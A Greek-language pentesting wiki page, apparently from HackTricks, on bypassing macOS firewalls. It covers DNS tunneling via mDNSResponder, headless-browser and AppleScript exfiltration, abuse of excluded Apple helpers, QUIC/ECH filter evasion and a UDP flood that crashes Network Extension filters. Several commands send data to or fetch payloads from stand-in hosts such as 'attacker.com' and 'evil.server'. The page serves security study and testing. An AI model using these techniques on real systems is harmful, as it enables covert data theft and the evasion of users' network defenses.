# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Παράκαμψη τειχών προστασίας στο macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Τεχνικές που έχουν εντοπιστεί

Οι παρακάτω τεχνικές έχουν αποδειχθεί αποτελεσματικές σε ορισμένες εφαρμογές τείχους προστασίας για macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Κατάχρηση ονομάτων λίστας επιτρεπόμενων

- Για παράδειγμα, ονομάζοντας το κακόβουλο λογισμικό με ονόματα γνωστών διεργασιών του macOS, όπως η **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Προσομοιωμένο κλικ

- Αν το τείχος προστασίας ζητήσει άδεια από τον χρήστη, κάντε το κακόβουλο λογισμικό να **κάνει κλικ στο «Να επιτρέπεται»**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Χρήση δυαδικών αρχείων υπογεγραμμένων από την Apple**

- Όπως το **`curl`**, αλλά και άλλα, όπως το **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Γνωστοί τομείς της Apple

Το τείχος προστασίας ενδέχεται να επιτρέπει συνδέσεις με γνωστούς τομείς της Apple, όπως οι **`apple.com`** ή **`icloud.com`**. Και το iCloud θα μπορούσε να χρησιμοποιηθεί ως C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Γενική παράκαμψη

Μερικές ιδέες για δοκιμή παράκαμψης τειχών προστασίας

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Έλεγχος επιτρεπόμενης κίνησης

Η γνώση της επιτρεπόμενης κίνησης θα σας βοηθήσει να εντοπίσετε πιθανούς τομείς στη λίστα επιτρεπόμενων ή εφαρμογές που επιτρέπεται να έχουν πρόσβαση σε αυτούς

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Κατάχρηση DNS

Στο macOS, μια διεργασία **δεν** επικοινωνεί απευθείας με τον διακομιστή DNS. Η επίλυση ονομάτων διαμεσολαβείται μέσω **XPC** από τον **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), μια δαίμονα συστήματος υπογεγραμμένη από την Apple, οπότε κάθε αναζήτηση στον υπολογιστή εξέρχεται από τον κεντρικό υπολογιστή ως κίνηση **από τον `mDNSResponder`** και όχι από τη διεργασία που την ξεκίνησε. Επομένως, τα τείχη προστασίας τείνουν να εμπιστεύονται άνευ όρων αυτήν τη δαίμονα — αν την απέκλειαν, θα διακοπτόταν η επίλυση ονομάτων σε όλο το σύστημα.<sup>[[1]](#references)</sup>

Έτσι, το DNS αποτελεί ένα κανάλι που παραμένει ανοιχτό ακόμη κι όταν το τείχος προστασίας αποκλείει τις ίδιες τις υποδοχές δικτύου του κακόβουλου λογισμικού:<sup>[[1]](#references)</sup>

1. Το κακόβουλο λογισμικό επιχειρεί να συνδεθεί με το `evil.com`. Η **δική του** εξερχόμενη σύνδεση ελέγχεται από το τείχος προστασίας και **αποκλείεται**.
2. Αντί γι' αυτό, το κακόβουλο λογισμικό ζητά από τον `mDNSResponder` να **επιλύσει** το `evil.com` μέσω XPC.
3. Το τείχος προστασίας ελέγχει το ερώτημα που προκύπτει, αναγνωρίζει ως αποστολέα τον έμπιστο επιλυτή ονομάτων της Apple και **το επιτρέπει**.
4. Το ερώτημα φτάνει στον διακομιστή DNS — και αν ο εισβολέας εκτελεί τον αυθεντικό διακομιστή για το `evil.com`, ελέγχει και τα δύο άκρα της επικοινωνίας.

Εφόσον ο εισβολέας ελέγχει αυτή τη ζώνη, δεν χρειάζεται ποτέ «σύνδεση»: τα δεδομένα διοχετεύονται κρυφά μέσα στις **ετικέτες ερωτημάτων** (π.χ. `<encoded-chunk>.evil.com`) και οι εντολές επιστρέφουν μέσα στις **εγγραφές απάντησης** (TXT, A, CNAME…), με τον κλασικό τρόπο διοχέτευσης μέσω DNS, μέσω μιας διεργασίας που είναι πλήρως στη λίστα επιτρεπόμενων.

Κάθε μη προνομιούχα διεργασία μπορεί να χειριστεί απευθείας τον δαίμονα, ένας εύκολος τρόπος να επιβεβαιώσετε ότι η διαδρομή είναι ανοιχτή:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Μέσω εφαρμογών περιήγησης

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Μέσω έγχυσης σε διεργασίες

Αν μπορείτε να **εισάγετε κώδικα σε μια διεργασία** που επιτρέπεται να συνδέεται με οποιονδήποτε διακομιστή, μπορείτε να παρακάμψετε τις προστασίες του τείχους προστασίας:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Πρόσφατες ευπάθειες παράκαμψης του τείχους προστασίας του macOS (2023-2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Παράκαμψη του φίλτρου περιεχομένου ιστού (Χρόνος επί οθόνης) – **CVE-2024-44206**
Τον Ιούλιο του 2024, η Apple διόρθωσε ένα κρίσιμο σφάλμα στο Safari/WebKit, το οποίο έθετε εκτός λειτουργίας το «Φίλτρο περιεχομένου ιστού» για ολόκληρο το σύστημα, που χρησιμοποιείται από τους γονικούς ελέγχους του Χρόνου επί οθόνης.
Ένα ειδικά διαμορφωμένο URI (για παράδειγμα, με διπλή κωδικοποίηση URL του «://») δεν αναγνωρίζεται από τη λίστα ελέγχου πρόσβασης (ACL) του Χρόνου επί οθόνης, αλλά γίνεται δεκτό από το WebKit, με αποτέλεσμα το αίτημα να αποστέλλεται χωρίς φιλτράρισμα. Επομένως, κάθε διεργασία που μπορεί να ανοίξει μια διεύθυνση URL (συμπεριλαμβανομένου κώδικα σε sandbox ή ανυπόγραφου κώδικα) μπορεί να αποκτήσει πρόσβαση σε τομείς που έχουν αποκλειστεί ρητά από τον χρήστη ή από ένα προφίλ MDM.<sup>[[2]](#references)</sup>

Πρακτική δοκιμή (μη ενημερωμένο σύστημα):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Σφάλμα στη σειρά κανόνων του Packet Filter (PF) στις πρώτες εκδόσεις του macOS 14 «Sonoma»
Κατά τη διάρκεια του κύκλου beta του macOS 14, η Apple εισήγαγε μια παλινδρόμηση στο περιτύλιγμα χώρου χρήστη γύρω από το **`pfctl`**.
Οι κανόνες που προστίθεντο με τη λέξη-κλειδί `quick` (την οποία χρησιμοποιούν πολλά kill switch VPN) αγνοούνταν σιωπηρά, προκαλώντας διαρροές κίνησης ακόμη κι όταν το γραφικό περιβάλλον ενός VPN ή τείχους προστασίας ανέφερε ότι η κίνηση είχε *αποκλειστεί*. Το σφάλμα επιβεβαιώθηκε από αρκετούς παρόχους VPN και διορθώθηκε στην RC 2 (έκδοση 23A344).<sup>[[6]](#references)</sup>

Γρήγορος έλεγχος διαρροών:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Κατάχρηση βοηθητικών υπηρεσιών υπογεγραμμένων από την Apple (παλαιά μέθοδος – πριν από το macOS 11.2)
Πριν από το macOS 11.2, η **`ContentFilterExclusionList`** επέτρεπε σε περίπου 50 δυαδικά αρχεία της Apple, όπως το **`nsurlsessiond`** και το App Store, να παρακάμπτουν όλα τα τείχη προστασίας με φίλτρο υποδοχών που υλοποιούνταν με το πλαίσιο Network Extension (LuLu, Little Snitch κ.λπ.).
Το κακόβουλο λογισμικό μπορούσε απλώς να εκκινήσει μια εξαιρούμενη διεργασία —ή να εισαγάγει κώδικα σε αυτή— και να διοχετεύσει κρυφά τη δική του κίνηση μέσω της υποδοχής που ήταν ήδη εγκεκριμένη. Η Apple αφαίρεσε πλήρως τη λίστα εξαιρέσεων στο macOS 11.2, αλλά η τεχνική εξακολουθεί να είναι σχετική σε συστήματα που δεν μπορούν να αναβαθμιστούν.<sup>[[3]](#references)</sup>

Παράδειγμα απόδειξης της ορθής λειτουργίας (πριν από την έκδοση 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH για παράκαμψη φίλτρων domain του Network Extension (macOS 12+)
Οι NEFilter Packet/Data Providers βασίζονται στα SNI/ALPN του TLS ClientHello. Με **HTTP/3 μέσω QUIC (UDP/443)** και **Encrypted Client Hello (ECH)** , το SNI παραμένει κρυπτογραφημένο, το NetExt δεν μπορεί να αναλύσει τη ροή και οι κανόνες ονόματος κεντρικού υπολογιστή συχνά αποτυγχάνουν με ασφαλή πρόσβαση, επιτρέποντας σε κακόβουλο λογισμικό να φτάσει σε αποκλεισμένους τομείς χωρίς να αγγίξει το DNS.<sup>[[5]](#references)</sup>

Ελάχιστο PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Αν το QUIC/ECH παραμένει ενεργοποιημένο, αυτός είναι ένας εύκολος τρόπος παράκαμψης του φιλτραρίσματος ονόματος κεντρικού υπολογιστή.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Αστάθεια του Network Extension στο macOS 15 «Sequoia» (2024–2025)
Οι πρώτες εκδόσεις 15.0/15.1 προκαλούν κατάρρευση σε φίλτρα **Network Extension** τρίτων (LuLu, Little Snitch, Defender, SentinelOne κ.λπ.). Όταν γίνεται επανεκκίνηση του φίλτρου, το macOS απορρίπτει τους κανόνες ροής του και πολλά προϊόντα επιτρέπουν την πρόσβαση σε περίπτωση αποτυχίας. Η υπερφόρτωση του φίλτρου με χιλιάδες σύντομες ροές UDP (ή η εξαναγκασμένη χρήση QUIC/ECH) μπορεί να προκαλεί επανειλημμένα την κατάρρευση και να αφήνει ένα χρονικό παράθυρο για C2/εξαγωγή δεδομένων, ενώ το GUI εξακολουθεί να δηλώνει ότι το τείχος προστασίας εκτελείται.<sup>[[4]](#references)</sup>

Γρήγορη αναπαραγωγή (ασφαλές εργαστηριακό μηχάνημα):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Συμβουλές εργαλείων για σύγχρονο macOS

1. Επιθεωρήστε τους τρέχοντες κανόνες PF που δημιουργούν τα τείχη προστασίας με GUI:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Καταγράψτε τα δυαδικά αρχεία που έχουν ήδη το δικαίωμα *outgoing-network* (χρήσιμο για αξιοποίηση υπαρχουσών δυνατοτήτων):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Καταχωρίστε προγραμματιστικά το δικό σας φίλτρο περιεχομένου Network Extension σε Objective-C/Swift.  
   Ένα ελάχιστο rootless PoC που προωθεί πακέτα σε μια τοπική υποδοχή είναι διαθέσιμο στον πηγαίο κώδικα του **LuLu** του Patrick Wardle.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: Δημιουργία και παραβίαση τειχών προστασίας macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Η παράκαμψη του φίλτρου περιεχομένου ιστού της Apple επιτρέπει απεριόριστη πρόσβαση σε αποκλεισμένο περιεχόμενο (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Η Apple αφαιρεί από το macOS λειτουργία που επέτρεπε στις εφαρμογές να παρακάμπτουν την ασφάλεια του τείχους προστασίας - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Προβλήματα σε προϊόντα κυβερνοασφάλειας μετά την ενημέρωση macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Χρησιμοποιήστε την προστασία δικτύου για να αποτρέψετε συνδέσεις του macOS με κακόβουλους ιστότοπους - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Διορθώθηκε σφάλμα στο τείχος προστασίας του macOS 14 Sonoma! - Ιστολόγιο Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
